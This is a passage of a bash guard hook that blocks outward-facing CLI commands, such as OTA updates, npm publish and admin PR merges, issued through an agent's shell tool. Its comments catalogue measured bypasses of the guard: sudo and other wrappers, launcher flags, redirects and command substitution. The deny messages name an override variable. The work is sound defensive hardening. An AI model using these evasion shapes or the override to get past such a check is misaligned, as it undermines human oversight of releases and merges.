# cost also grows with the square of the line count: 50000 newlines before a hidden OTA update
# took 0.9 s, 150000 took 7.6 s and 199000 took 13.6 s, under the character cap above. The two
# costs add: just under 200000 characters, 2000 lines took 4.2 s, 20000 lines 5.3 s and 50000
# lines 8.0 s; the slowest shape under both caps, a heredoc of `$`-words, 7.2 s (8.4 s on a
# loaded machine). Above 20000 lines this denies too. A count that is empty or not a number
# denies.
_out_lines=$(printf '%s' "$CMD" | tr -dc '\n' | wc -c | tr -d '[:space:]')
case "$_out_lines" in ''|*[!0-9]*) _out_lines=999999999 ;; esac
if [ "$_out_lines" -gt 20000 ]; then
  deny "guard-outward-cli: this command is $_out_lines lines long and names (or could build) an outward-facing CLI word; above 20000 lines the hook may not finish reading it inside its timeout, so it fails closed instead of timing out. Write the large content to a file with a file tool and run a short command, or bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
# If the shared lib is unsourceable (broken install), jq IS available here
# (the no-jq branch above already returned) and deny() is already defined —
# fall back to the SAME crude smell test used by the no-jq path, applied to
# the already-extracted CMD, rather than silently allowing every command.
# (A previous version of this hook exited 0 here on the false premise that
# "the no-jq path already covers this" — jq-present + lib-missing is a
# DIFFERENT condition the no-jq branch never runs for, so nothing covered it.)
if ! lib_loads "$HERE/lib/cmd-detect.sh" || ! . "$HERE/lib/cmd-detect.sh" 2>/dev/null || ! declare -F cmd_bare >/dev/null; then
  if crude_smells_outward "$CMD"; then
    deny "guard-outward-cli: lib/cmd-detect.sh is unsourceable (broken install) - failing closed via the crude smell test for a command that looks like an outward-facing CLI mutation. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  allow
fi

# --- command-position anchors (must follow the lib source: _CMD_REDIR) -------
# Command-position building blocks — GUARD-LOCAL widened copies of
# lib/cmd-detect.sh's `_CMD_POS_*`. See the header's "COMMAND-POSITION ANCHORS
# ARE GUARD-LOCAL" note for why these are not upstreamed. `!` is deliberately
# NOT first in the prefix bracket class (a leading `!`/`^` reads as negation to
# some bracket-expression implementations); a backtick inside a single-quoted
# shell string is literal, so no escaping is needed for either constant.
# Factored out of _OUT_POS_PREFIX so a PATH-QUALIFIED spelling of the same wrapper words can be
# matched without duplicating the list (a second copy would drift). _OUT_POS_PREFIX below is
# reassembled from this and expands byte-identically to its pre-factoring form -- measured by
# hashing both expansions at the time of the change.
#
# An earlier version of this comment said that identity was 'asserted in the self-test'. It was
# NOT: no test compared the expansion against anything, and an inert widening of this constant
# was measured to move _OUT_POS_PREFIX from 243 to 267 bytes with the suite still reporting 851
# passed, 0 failed. A measurement written into a comment is not a guard. The guard is the pinned
# definition-line hash in test-guard-outward-cli.sh, which reddens on any edit here.
#
# DO NOT widen this constant to close a new wrapper-word gap. Every widening reaches
# _OUT_POS_PREFIX, which _OUT_POS_PREFIX_W and _OUT_POS_PREFIX_LP are both derived from, so it
# lands on EVERY command-position deny decision in this file at once -- including the count and
# `grep -oE` extraction consumers, where widening is not monotone-safe.
#
# No use-site COUNT is stated here on purpose. Two were, and both went stale inside the round
# that wrote them: "roughly 24", then "28" -- the latter written into this comment by the very
# commit whose refactor moved 10 of those sites to _OUT_POS_PREFIX_W. Derive it with grep at the
# moment you need it. And note that _OUT_POS_PREFIX_W is NO LONGER boolean-only either: round 5
# made it the axis, so it now feeds counts and extractors too, each paired (see its own header).
#
# To add a new PRIVILEGE-style word that execs its argument, use _OUT_PRIV_WORD, which is
# defined after _OUT_FLAG_RUN and therefore absorbs the flagged spelling (`sudo -E`, `sudo -u ci`)
# as well as the bare one. A word added to THIS list cannot, because this constant is defined
# above _OUT_FLAG_RUN -- that was measured, not assumed: the bare-word version of the round-5
# privilege fix closed `sudo eas update` while `sudo -E eas update` stayed ALLOW.
_OUT_WRAPPER_WORD='([A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*|env|command|builtin|exec|nohup|setsid|then|do|else|elif|time|'"$_CMD_REDIR"')'
_OUT_POS_PREFIX='(^|[;&|(`{!])[[:space:]]*('"$_OUT_WRAPPER_WORD"'[[:space:]]+)*'
_OUT_POS_SUFFIX='([[:space:]]|[);&|`{}<>]|$)'
# NON-SWALLOWING variant for a clause-cut whose downstream check DECIDES AN
# ALLOW on flag presence (currently: the `gh pr merge` --auto clause below —
# see its CLAUSE= comment for the full account of why this exists). Plain
# `${_OUT_POS_SUFFIX}[^;&|]*` CONSUMES the boundary character and then keeps
# capturing past it: when that boundary is whitespace this is correct and
# intended (more of the SAME clause follows, e.g. `merge 42 --auto`), but
# when the boundary is a hard separator/bracket (`;`,`&`,`|`,`)`,backtick,
# `{`,`}`) the verb's own clause has NO more of its own arguments — anything
# after that character belongs to a DIFFERENT command or construct, and must
# not be captured into THIS clause. This variant only continues capturing
# after WHITESPACE; a hard-separator or end-of-string boundary ends the
# clause immediately, with nothing captured past it — mirroring real bash
# command-position semantics exactly (verified: `gh pr merge;curl --auto`
# treats `curl` as a wholly separate command bash-side too).
#
# ROUND 5 (2026-09-02, independent baseline-reviewer finding on round 3's own
# fix): branch 1's continuation-stop class `[^;&|]*` only excluded `;`/`&`/`|`
# — it did NOT match branch 2's own boundary set (`)`,backtick,`{`,`}`), so
# once ANY argument preceded the boundary (branch 1 fires instead of branch
# 2), the swallow reopened for those four characters. Live, verified bypass
# for two of them: `$(gh pr merge 42)curl --auto` and `` `gh pr merge 42`curl
# --auto `` both silently ALLOWED — real bash executes `gh pr merge 42`
# UNCONDITIONALLY as the command-substitution subprocess, with no --auto
# reaching it at all, before ever getting to the `curl --auto` half; verified
# with a paired deny control and traced to the same CLAUSE=[...] literal the
# round-3 comment above describes. `{`/`}` in this same arg-present position
# are DIFFERENT: verified via `bash -c 'for w in ...; do printf "[%s]\n"
# "$w"; done'` that `gh pr merge 42{,x}curl --auto` real-bash-expands to
# `--auto` as a genuine SEPARATE argument of the SAME `gh pr merge` command
# (comma-brace-expansion splits words, it does not glue two commands
# together), and a bare `}` (no matching `{`, so no expansion at all) simply
# stays glued into the preceding argument token with `--auto` following as a
# normal, space-separated, genuine argument — in both cases `--auto`
# genuinely reaches `gh`, so ALLOW was never actually wrong for `{`/`}` here.
# Branch 1 is widened to the full `)`,backtick,`{`,`}` set anyway, matching
# branch 2 exactly on principle (the two branches partition one boundary
# concept and must not silently diverge again) and erring toward the
# established deny-conservative precedent for `{`/`}` set by round 1's fix to
# `_OUT_POS_SUFFIX` itself — this denies two more, harmless-but-bizarre
# shapes (a literal `}`/comma-brace glued straight onto a merge argument) as
# a side effect, never removes a real ALLOW: the sanctioned
# `gh pr merge --auto` / `gh pr merge 42 --auto --squash --delete-branch`
# paths contain none of `;&|)`{}` before `--auto` and are unaffected. Full
# 16-shape {zero-arg,arg-present}×{;,&,|,),backtick,{,},EOS} sweep and
# mutation evidence in
# docs/solutions/logic-errors/cmd-position-anchor-missed-brace-backtick-bang-boundaries-2026-08-28.md's
# "round 5" section.
_OUT_POS_SUFFIX_MERGE_CLAUSE='([[:space:]][^;&|)`{}]*|[);&|`{}<>]|$)'

# INTERIOR SEPARATOR — the drop-in replacement for a bare `[[:space:]]+` between
# two REQUIRED-ADJACENT words (tool->verb, namespace->verb). Bash tokenizes a
# redirect out of argv WHEREVER it sits, including between a tool word and its
# verb, so `eas>/dev/null update`, `eas >/dev/null update` and `eas 2>&1 update`
# all build the SAME argv as the plain spaced form this guard correctly denies
# (verified by execution with PATH-shadowed argv-printing stubs, not by reading).
# Before this constant every such slot hardcoded `[[:space:]]+`, and a redirect is
# not whitespace, so the verb pattern never matched AT ALL — a TOTAL detection
# failure for every gated family, which is why even the --repo cross-repo egress
# check was skipped. No character-class widening could reach it: findings A (a
# redirect closing the VERB) and B (a redirect BEFORE the command) were BOUNDARY
# problems, where the verb sits next to an unaccepted character; this is a
# SEPARATOR problem, where the two words are pushed apart by a token the pattern
# does not model.
#
# THE SHAPE IS NOT INTERCHANGEABLE WITH THE OBVIOUS ALTERNATIVE:
#   * At ZERO iterations it reduces to EXACTLY `[[:space:]]+`. So the only inputs
#     whose decision can change are those carrying a redirect operator between two
#     required-adjacent words; every redirect-free command decides byte-identically
#     to before. That is the monotonicity argument this change rests on, and it is
#     what makes the false-positive population ENUMERABLE rather than merely
#     sampled — a command containing no `<`/`>` cannot flip, so the harvest is a
#     census, not a survey.
#   * The MANDATORY TRAILING `[[:space:]]+` is load-bearing, not tidiness. The
#     looser `([[:space:]]|REDIR)+` form additionally matches `eas>/dev/nullupdate`
#     — which REAL BASH DOES NOT RUN as the invocation it resembles: it redirects
#     to a file named `/dev/nullupdate`, and (measured with argv stubs) bash cannot
#     create that file, so it never execs `eas` at all. That row is pinned in
#     test-guard-outward-cli.sh and is the only CONTROL ROW that goes RED on a
#     "simplification" to the looser form — confirmed by running that mutation,
#     not assumed. (Corrected 2026-09-07: this said "is the ONE that goes RED",
#     which is false — the mutation turns TWO assertions red, that control plus
#     the structural shape check added later. Third instance in this PR of a
#     count going stale because a structural assertion was added after the
#     sentence was written; the qualifier "control row" is what makes it durable.)
#     `eas > update` is NOT such a discriminator, and an earlier revision of this
#     comment wrongly claimed it was: under BOTH forms `_CMD_REDIR`'s target class
#     greedily absorbs `update` as the redirect's FILENAME, leaving no verb to
#     match, so both correctly allow. It is kept as a plain false-positive control
#     (real bash runs `eas` with NO arguments there), not as mutation evidence.
#   * `[[:space:]]*` INSIDE the group and `+` outside, so a GLUED redirect has no
#     hole. This is precisely the shape lib/cmd-detect.sh's `_CMD_GIT_GLOBALS`
#     (:151) has already shipped for the git family — see its own comment for the
#     identical `*`-vs-`+` reasoning. Generalised here, deliberately NOT reinvented:
#     a second, subtly-different redirect pattern in this codebase is exactly how
#     `GH_API_CLAUSE` came to be missed.
#
# MUST STAY BELOW THE LIB SOURCE: it interpolates `$_CMD_REDIR`.
#
# THE FAILURE MODE IS LOUD, NOT SILENT — corrected 2026-09-07 after MEASURING it.
# Every copy of this warning in this file, the corpus and the test suite used to
# say a misordered definition "expands to the empty string — no error, suite
# green, bypass open". That was inherited prose, never run. This file sets
# `set -uo pipefail`, and nothing defines `_CMD_REDIR` except the lib, so above
# the source it is UNBOUND, not empty. Measured by moving the definition to
# immediately above the source and changing nothing else:
#
#   stderr: guard-outward-cli.sh: line 1453: _CMD_REDIR: unbound variable
#   stdout: (empty)                       suite: 53 passed, 495 failed
#
# The CONSEQUENCE the old wording named is still right — a hook that aborts with
# no JSON emits no deny, so the bypass is open — but it gets there by crashing,
# not by silently degrading. Worth the correction because a maintainer reasoning
# from "no error, suite green" would conclude the ordering constraint is
# untestable, when in fact any test at all catches it.
#
# Pinned by BEHAVIOUR rather than a `[ -n ]` assertion: 495 of 559 assertions go
# RED on the misordering, and the structural shape check below fails too.
#
# COST, MEASURED rather than assumed (project_per_bash_hook_overhead). This is a
# NESTED quantifier — `(...)*` followed by `+` — interpolated at 30 separator
# slots across 20 distinct patterns in
# a hook that runs on EVERY Bash tool call, which is the shape that produces
# catastrophic backtracking when it produces it at all. It does not here: macOS
# grep -E runs these as a DFA. Before/after, 10 invocations each, several runs:
# a command with no gated needle takes the fast-path exit at ~11 ms UNCHANGED
# (the overwhelming majority of calls); gated paths track their own baseline
# within run-to-run noise. Inputs shaped to punish a backtracking engine — 400
# spaces after a gated tool word, 120 chained redirects before the verb, 300 bare
# `>` glued to one — cost the SAME as an ordinary gated command, not more. If this
# constant is ever rewritten, re-measure that third row: it is the one that would
# expose a quadratic form.
#
# DELIBERATELY NOT APPLIED to crude_smells_outward's degraded mirror (search this
# file for `[^a-zA-Z]+`). That function runs on the no-jq and no-lib paths, which
# reach it BEFORE/WITHOUT the lib source, so `$_CMD_REDIR` there WOULD be the empty
# string — the same ordering trap in a new location, and under `set -u` it would
# also dirty stderr and break every allow assertion. Its `[^a-zA-Z]+` separator
# already absorbs letter-FREE redirects (`2>&1`) but not letter-bearing ones
# (`>/dev/null` — the `dev` breaks the class); that asymmetry is recorded in
# DOCUMENTED RESIDUALS rather than papered over.
# THE SURVIVING ROWS ARE NAMED, not left as a general asymmetry, because a residual stated as a
# property is one nobody can check and one a later reader cannot tell has shrunk. As of
# 2026-09-17 exactly FOUR corpus rows are DENY on the precise path and ALLOW on all three
# degraded paths, and they are pinned that way per-path in repro-outward-cli-corpus.sh:
#     flagadjfd-npmlog   flagadjglue-npmlog   flagadjsp-npmlog   flagadjsp-yarncwd
# All four are the `npm`/`yarn` run-script clause reached through the `[^a-zA-Z]+` separator.
# THE SET USED TO BE SIX. `flagadjfd-ghcomment` and `flagadjfd-ghcreate` were closed by PR #939,
# which widened the crude `--repo` mirror to the precise path's own redirect spelling
# `([^;&|]|&[0-9-]|&[<>]|[<>]&|&?[<>]+&?[|!])*` — so the `gh` half of this residual is DONE and
# only the npm/yarn half survives. Re-derive from the per-path pins before quoting either
# number; the pin list is the authority, not this comment.
_OUT_SEP='([[:space:]]*'"$_CMD_REDIR"')*[[:space:]]+'
# _OUT_DD -- optional `--` words (one or more) between a gated eas/railway binary and its verb (2026-11-25).
# `npm exec <pkg> -- <args>` is npm's documented spelling: npm removes the `--` and runs
# `<pkg> <args>` (measured with `npm exec node -- -e ...`), so `npm exec eas-cli -- update`
# IS `eas update`, and it was ALLOWED because every verb check wanted the verb to be the word
# right after the binary. Flag-shaped words in front of the `--` are absorbed with it
# (`npm exec eas-cli --yes -- update`: npm takes `--yes` for itself, then removes the `--`),
# but ONLY when a `--` follows them, and NOT a flag's separate value word. Under `npm exec`/
# `npm x`, and for bare `npm publish`, the checks put _OUT_NPM_FLAGS in front of _OUT_DD, which
# also takes npm's flags with no `--` and a flag's value word (2026-11-26); under the other
# launchers `--loglevel error -- update` is still allowed (docs/harness-residuals.md). Used
# wherever a gated verb follows a gated binary: the
# eas and railway verb checks (bare and launcher; in the two-word railway checks before EACH
# word, because npm removes the first `--` wherever it sits), both `npm publish` checks
# (`npm -- prefix` runs `prefix`), the two package-directory checks, and the first half of
# the expansion-in-the-verb-slot check. NOT used in the brace-range and brace-list counters
# (`eas -- {update,}`: docs/harness-residuals.md). Bare and launcher alike:
# `npx`/`bunx` pass the `--` on to the binary (measured) and what eas or railway then do with
# it was NOT measured, so those and the bare `eas -- update` deny as well. It widens only
# what sits BEFORE a gated verb, so a command with no gated verb after the `--`
# (`npm exec eas-cli -- whoami`, `npm exec tsc -- --noEmit`) is unaffected. Any OTHER flag in
# that slot (`eas --json update`) is still not absorbed: docs/harness-residuals.md.
_OUT_DD='(('"$_OUT_SEP"'-[^[:space:];&|()`{}<>]*)*'"$_OUT_SEP"'--)*'

# `_OUT_FLAG_RUN` — MOVED HERE (2026-09-16, round-2 security review of
# todos/archive/P1-2026-09-13-launcher-family-and-absolute-path-defeat-the-outward-cli-guard.md)
# from its original position, immediately above the `npm run`/OTA-script
# check further down, so `_OUT_LAUNCHER` below can reuse it — `set -uo
# pipefail` is active, so a forward reference to a not-yet-assigned variable
# would be a hard error, not silently empty. The assignment is the single
# canonical copy; the extensive design rationale for WHY this grammar looks
# the way it does (flag-value absorption, interior-redirect slots, the
# `npm run --silent`-class bypass this closes) still lives at the original
# site, right above its primary use site, with a pointer back here — see
# "MOVED to _OUT_SEP's definition" in that comment. Two literal copies of one
# grammar is exactly what this file's `_OUT_GH_GLOBALS` (taken by reference,
# not re-spelled) already avoids elsewhere; this follows the same rule.
_OUT_FLAG_RUN='('"$_OUT_SEP"'-{1,2}[^[:space:]]*('"$_OUT_SEP"'[^-[:space:]][^[:space:]]*)?)*'"$_OUT_SEP"

# PRIVILEGE PREFIX (round 5, 2026-09-16). `sudo eas update --branch production` and
# `sudo npx eas update --branch preview` were live ALLOWs on `main` and on this branch.
# Deliberately NOT added to _OUT_WRAPPER_WORD, for two reasons that both matter:
#   1. That constant is defined ~150 lines ABOVE _OUT_FLAG_RUN, so a plain word added there
#      cannot absorb a FLAGGED privilege call. Measured: adding the bare word closed
#      `sudo eas update` while `sudo -E eas update`, `sudo -u ci eas update` and
#      `sudo --preserve-env npx eas update` all stayed ALLOW. Shipping that would be the same
#      half-closed axis this round was opened to fix -- the bare spelling denied, its
#      one-flag sibling open.
#   2. _OUT_WRAPPER_WORD feeds _OUT_POS_PREFIX, which the test suite pins by hash and which
#      review verified byte-identical to dbf15cdc. Adding capability HERE instead keeps both
#      properties intact: the new reach lands only in _OUT_POS_PREFIX_W, whose consumers are
#      all paired count+extractor or boolean sites.
# `corepack` is here rather than in the launcher list because it is a SHIM in front of a
# launcher (`corepack npx ...`), not a launcher that takes a package argument itself.
# ARGUMENT-TAKING WRAPPERS (2026-11-26). Each of these runs its operands as a command, so the
# word after its flags is in command position: `nice`, `ionice`, `stdbuf`, `unbuffer`,
# `caffeinate` (macOS), `chronic`, `xargs` (stdin's words are appended), `watch` (through
# `sh -c`) and zsh's `nocorrect`/`noglob`. `timeout`/`gtimeout`, `chrt`, `taskset` and `flock`
# first take ONE positional word (a duration, priority, CPU mask or lock file). All were
# ALLOWED (`nice eas update`, `timeout 60 npm publish`); the header listed `timeout 30 eas
# update` as a residual. They share the privilege words' flag run, so they share its
# over-read: a flag's optional value word can swallow a non-gated command
# (`xargs -n1 echo eas update` denies, as `sudo -E echo eas update` already did) -- the safe
# direction. `time` stays in _OUT_WRAPPER_WORD (`time -p` already denied through it).
# Review of that change (2026-11-26, all ALLOWED on `main`) added: `arch` (`arch -arm64 CMD`,
# an everyday Apple Silicon idiom), Homebrew's `gnice`/`gstdbuf`, BSD `script` (`script -q
# /dev/null CMD`, a fake TTY: one positional word, the output file), and the environment and
# secret runners, each with its subcommand: `op run`, `dotenvx run`, `volta run`, `fnm exec`,
# `asdf exec`, `mise exec`/`mise x` (with any `tool@version` specs) and `direnv exec DIR`. The
# positional word uses the flag-value class, so an expansion is a word too (`timeout ${T:-60}`,
# `timeout $((30*2))` were allowed while `timeout $T` denied).
_OUT_ARGWRAP_POSWORD='[^-[:space:]][^[:space:]]*'
# OTHER RUNNERS AND UNLISTED WRAPPERS (2026-11-26, all ALLOWED on `main`). Flag-only: the
# tracers and sandboxes `strace`, `ltrace`, `valgrind`, `proxychains`/`proxychains4`,
# `torsocks`, `numactl`, `cpulimit`, `unshare`, `nsenter`, `pkexec`, `rlwrap`,
# `dbus-run-session`, `firejail`, `systemd-run`, `xvfb-run`, and `parallel` (its command
# template comes first: `parallel eas update ::: a`). One positional word: `faketime TIME`
# (often quoted with a space, so a quoted string is a word here), `chroot DIR`, `ssh HOST` (the
# remote command still publishes), and `nvm exec [VERSION]` (the version is optional, so it is
# in both arms). `find`/`gfind` take any words before `-exec`/`-execdir`/`-ok`/`-okdir`, and
# `fd`/`fdfind` before `-x`/`--exec`/`-X`/`--exec-batch`; those words stop at `;`, `&` and `|`
# (an escaped `\;`, a previous `-exec`'s end, is a word), so a later command's `-exec` text
# is not read as find's. Same over-read as the rest: `ssh -t host echo eas update` denies.
_OUT_QPOSWORD="('[^']*'|\"[^\"]*\"|${_OUT_ARGWRAP_POSWORD})"
# faketime stops reading options at the first word it does not know and takes that word as the
# time even when it starts with `-` (`faketime -1d CMD`, `faketime -f -1d CMD`, `faketime -- CMD`;
# libfaketime's src/faketime.c), so its time word may be a dash word too (security review).
# Close relatives the security review found ALLOWED, the ones a Node repo reaches for:
# `cross-env A=1 CMD` (its `NAME=value` words), `dotenv -e .env -- CMD`, `env-cmd -f .env CMD`,
# `doppler run`/`infisical run`, `nodemon --exec CMD`, `sshpass -p pw ssh HOST CMD`,
# `autossh`/`slogin HOST CMD` and GNU `sem` (parallel's semaphore mode).
_OUT_FAKETIME_WORD="(${_OUT_QPOSWORD}|-[^[:space:]]*)"
_OUT_FIND_WORD='([^[:space:];&|]|\\;)+'
_OUT_PRIV_WORD='((sudo|doas|corepack|nice|gnice|ionice|stdbuf|gstdbuf|unbuffer|caffeinate|chronic|xargs|watch|nocorrect|noglob|arch|strace|ltrace|valgrind|proxychains4?|torsocks|numactl|cpulimit|unshare|nsenter|pkexec|rlwrap|dbus-run-session|firejail|systemd-run|xvfb-run|parallel|sem|sshpass|dotenv|env-cmd|nodemon|((op|dotenvx|volta|doppler|infisical)'"$_OUT_SEP"'run)|((fnm|asdf|nvm)'"$_OUT_SEP"'exec)|busybox|niceload|env_parallel|fakeroot|fakechroot|proot|schroot|(bwrap('"$_OUT_SEP"'[^[:space:]]+)*)|run0|runuser|setpriv|dbus-launch|systemd-inhibit|torify|tsocks|ssh-agent|heaptrack|prlimit|trickle|sandbox-exec|ifne|chpst|watchexec|entr|cgexec|screen|((uv|poetry|pipenv|conda|pixi|devbox|hatch|pdm|rye)'"$_OUT_FLAG_RUN"'run)|(nodenv'"$_OUT_FLAG_RUN"'exec)|(perf'"$_OUT_FLAG_RUN"'(stat|record|trace))|(chamber'"$_OUT_FLAG_RUN"'exec('"$_OUT_SEP"'[^[:space:]]+)*'"$_OUT_SEP"'--)|(git'"$_OUT_FLAG_RUN"'(bisect'"$_OUT_SEP"'run|submodule'"$_OUT_FLAG_RUN"'foreach))|(tmux'"$_OUT_FLAG_RUN"'(new|new-session|neww|new-window|splitw|split-window|respawnp|respawn-pane|respawnw|respawn-window))|(nix'"$_OUT_FLAG_RUN"'(develop|shell)('"$_OUT_SEP"'[^[:space:]]+)*'"$_OUT_SEP"'(-c|--command))|(gdb('"$_OUT_SEP"'-[^[:space:]]*)*'"$_OUT_SEP"'--args)|(lldb('"$_OUT_SEP"'-[^[:space:]]*)*'"$_OUT_SEP"'--))'"$_OUT_FLAG_RUN"'|(timeout|gtimeout|chrt|taskset|flock|script|setarch|lckdo|(direnv'"$_OUT_SEP"'exec)|((docker|podman)'"$_OUT_FLAG_RUN"'(container'"$_OUT_FLAG_RUN"')?(exec|run))|((docker'"$_OUT_FLAG_RUN"'compose|docker-compose|podman-compose)'"$_OUT_FLAG_RUN"'(exec|run))|((kubectl|aws-vault)'"$_OUT_FLAG_RUN"'exec)|(n'"$_OUT_FLAG_RUN"'exec))'"$_OUT_FLAG_RUN$_OUT_ARGWRAP_POSWORD$_OUT_FLAG_RUN"'|cross-env(-shell)?'"$_OUT_FLAG_RUN"'([A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*'"$_OUT_SEP"')*|(chroot|ssh|autossh|slogin|rsh|mosh|(nvm'"$_OUT_SEP"'exec))'"$_OUT_FLAG_RUN$_OUT_QPOSWORD$_OUT_FLAG_RUN"'|faketime'"$_OUT_FLAG_RUN$_OUT_FAKETIME_WORD$_OUT_FLAG_RUN"'|(g?find('"$_OUT_SEP$_OUT_FIND_WORD"')*'"$_OUT_SEP"'-(exec|execdir|ok|okdir)|fd(find)?('"$_OUT_SEP$_OUT_FIND_WORD"')*'"$_OUT_SEP"'(-x|--exec|-X|--exec-batch))'"$_OUT_SEP"'|(mise|rtx)'"$_OUT_SEP"'(exec|x)'"$_OUT_FLAG_RUN"'([^-[:space:]][^[:space:]]*@[^[:space:]]*'"$_OUT_FLAG_RUN"')*)'

# LAUNCHER/PATH AXIS (todos/archive/P1-2026-09-13-launcher-family-and-absolute-path-defeat-the-outward-cli-guard.md).
# Defined HERE, after `_OUT_SEP`, not beside `_OUT_POS_PREFIX`/`_OUT_POS_SUFFIX`
# above, because every internal word-to-word gap below (`npm`->`exec`,
# `pnpm`->`dlx`/`exec`, `yarn`->`dlx`/`exec`, `bun`->`x`/`run`) is spelled with
# `$_OUT_SEP`, not a hardcoded `[[:space:]]+` — the SAME "interior redirect can
# sit in this exact slot" reasoning `_OUT_SEP` itself exists for
# (`npm 2>&1 exec eas update` must be caught the same way `npm 2>&1 publish`
# already is), and the ONLY way to avoid re-deriving that absorber a second
# time. A first draft of this block used a literal `[[:space:]]+` here and was
# caught by this file's own structural drift-detection assertion in
# test-guard-outward-cli.sh (search "hardcoded \[\[:space:\]\]\+ separator") —
# it flags exactly this shape (a gated word — `npm`/`pnpm`/`yarn` are already
# on its list — glued to a literal `[[:space:]]+` on a non-comment line) as a
# family the interior-redirect absorber missed. It was right twice over: both
# a false alarm on the SCANNER's own terms (this launcher-syntax gap is not
# the tool->verb gap the pin was written for) and a genuine, independently
# real gap (the redirect WOULD have slipped through) — fixed by the same edit.
#
# `_OUT_POS_PREFIX` is NOT widened for this axis. DERIVE ITS USE-SITE COUNT WITH GREP
# AT THE MOMENT YOU NEED IT; do not quote a number from this comment. Two successive
# figures written here ("roughly 24", then "28") were each invalidated by the round
# that wrote them, and a third ("24 call sites") was measured at round 10 to match no
# tree in this PR's history — not the commit that wrote it, and not this head. The
# PROPERTY is what matters, and it is stable: not all consumers are safe to widen — `_OUT_BR_RANGE_ALREADY_HANDLED` (an
# EXCLUSION — widening it REMOVES denies), the `gh pr merge` --auto CLAUSE=
# cut (an ALLOW-deciding extraction — widening moves what `head -1` picks),
# and the `gh pr merge`/`gh pr create`/`gh api` OCCURRENCE COUNTERS (widening
# a matcher is monotone on a boolean read and NOT on a count — see
# docs/solutions/logic-errors/widening-is-monotone-on-a-boolean-read-not-on-a-count-2026-09-14.md;
# a longer prefix match can absorb text that would have started a second,
# separate occurrence, silently lowering a count an ambiguity-refusal depends
# on). Composing a SEPARATE, narrowly-scoped detector instead — reusing this
# anchor's own primitives, per
# docs/solutions/conventions/compose-precise-detector-from-shared-primitives-without-widening-extractor-2026-09-14.md
# — leaves the BOOLEAN consumers untouched.
#
# BUT NOT ALL OF THEM, AND THAT IS DELIBERATE. An earlier revision of this paragraph
# claimed the composition "leaves every one of those sites byte-for-byte untouched".
# That is false at this head: rounds 5-7 of this same PR deliberately REPOINTED the
# four unsafe consumers named just above — `_OUT_BR_RANGE_ALREADY_HANDLED`,
# `GH_PR_MERGE_RE`, `GH_PR_CREATE_RE` and `GH_API_RE` — from `${_OUT_POS_PREFIX}` to
# the strictly wider `${_OUT_POS_PREFIX_W}`, because leaving them behind was itself the
# bypass (a wrapper word in front of an admin merge). Each moved together with its own
# count or extractor and in its own polarity; see `_OUT_POS_PREFIX_W`'s comment below.
# So the rule is not "never widen these" but "never widen these WITHOUT moving the
# count/extractor with them and measuring that nothing goes DENY -> ALLOW".
#
# `_OUT_LAUNCHER` — the measured, non-exhaustive set of launcher forms that
# hand their first argument to `exec`/spawn without ever consulting PATH:
# `npx`, `npm exec`, `bunx`, `bun x`, `bun run`, `pnpm dlx`, `pnpm exec`,
# `yarn dlx`, `yarn exec`. `npm exec` resolves via `libnpmexec`'s
# `needPackageCommandSwap` — a local package bin, then `node_modules/.bin`,
# then npm's global bin — never `PATH`, so a PATH-only wrapper (the sibling
# P1 todo's mitigation) does not reach this axis; see the todo's own Summary
# for the read-the-resolution-code account.
#
# FLAG SLOT (round-2 security review, 2026-09-16): the first revision of this
# constant modeled flag tolerance as a CLOSED per-launcher enumeration — `npx`
# got exactly `(-y|--yes)`, `npm exec` got exactly an optional `--`, every
# other launcher got none. Any OTHER real flag defeated every check built on
# this constant, INCLUDING the gh-family blanket-deny below. Measured ALLOW
# pre-fix: `npm exec --yes eas update`, `npm exec -y eas update`, `bunx --bun
# eas update`, `npx -q eas update`, and — reaching an unreviewed,
# branch-protection-bypassing admin merge — `npx -q gh pr merge 42 --auto`.
# `_OUT_FLAG_RUN` (defined just above, moved here from its original site next
# to the `npm run`/OTA-script check for exactly this reuse) is this file's
# own established idiom for "an arbitrary run of flags between two
# required-adjacent words" — already used for the `npm run`/`run-script`
# boundary. Trailing `$_OUT_FLAG_RUN` replaces the old bare trailing
# `$_OUT_SEP` and the two closed per-launcher optional-flag sub-groups it
# rendered redundant. This is a pure WIDENING of what `_OUT_LAUNCHER` matches
# (`_OUT_FLAG_RUN` at zero iterations is byte-identical to the `_OUT_SEP` it
# replaces — the same "deny-shaped, so widening is monotone" property that
# constant's own header comment documents).
#
# CONSUMERS — DERIVE THE LIST, DO NOT QUOTE THIS SENTENCE'S ARITY. Run
# `grep -n '\${_OUT_LAUNCHER}' "$0"`. At the round-9 head that returns THREE sites,
# and they are NOT all boolean, which is why an earlier revision of this comment
# ("exactly two consumers, both boolean") was false and had to be replaced:
#   * `_OUT_POS_PREFIX_LP`          — boolean `grep -Eqi`. Widening is monotone.
#   * the GAP-1 ambiguous-flag check — boolean `grep -Eqi`. Widening is monotone.
#   * `_OUT_OPT_QUAL`               — NOT boolean. It feeds the brace-range
#     EXCLUSION `_OUT_BR_RANGE_ALREADY_HANDLED` (where widening REMOVES denies,
#     the one direction that can open a hole while looking like a tightening) and
#     THREE `grep -oE` EXTRACTORS in `_OUT_BR_OCC` (where a longer match can absorb
#     what would have started a second one — not monotone on a count).
# `_OUT_OPT_QUAL` was added by round 6 while this comment still claimed two boolean
# consumers, so the sentence went stale inside the same PR that invalidated it — the
# exact failure this file warns about for use-site counts. Any future widening of
# `_OUT_LAUNCHER` must MEASURE the exclusion and the extractors, not assume them:
# print the verdict for a brace-range row through each launcher spelling before and
# after, and require that nothing moves DENY -> ALLOW. See
# docs/solutions/logic-errors/widening-is-monotone-on-a-boolean-read-not-on-a-count-2026-09-14.md
# and docs/solutions/conventions/compose-precise-detector-from-shared-primitives-without-widening-extractor-2026-09-14.md.
#
# ROUND 9 applies `_OUT_FLAG_RUN` to the INTERIOR word-to-word gaps as well
# (`npm`->`exec`/`x`, `bun`->`x`/`run`, `pnpm`->`dlx`/`exec`, `yarn`->`dlx`/`exec`),
# not just the trailing slot. Rounds 2-8 left those gaps on plain `$_OUT_SEP` and
# justified it with "no bypass through that specific slot was measured" — which was
# untrue at the time it was written, because repro-outward-cli-corpus.sh pinned
# `npm --loglevel=silent exec eas update` ALLOW in this same file set. Measured at
# round 9, one token moved one word left: `npm exec -s <OTA>` DENY vs
# `npm -s exec <OTA>` ALLOW, and `npm exec gh pr merge 42 --admin` DENY vs
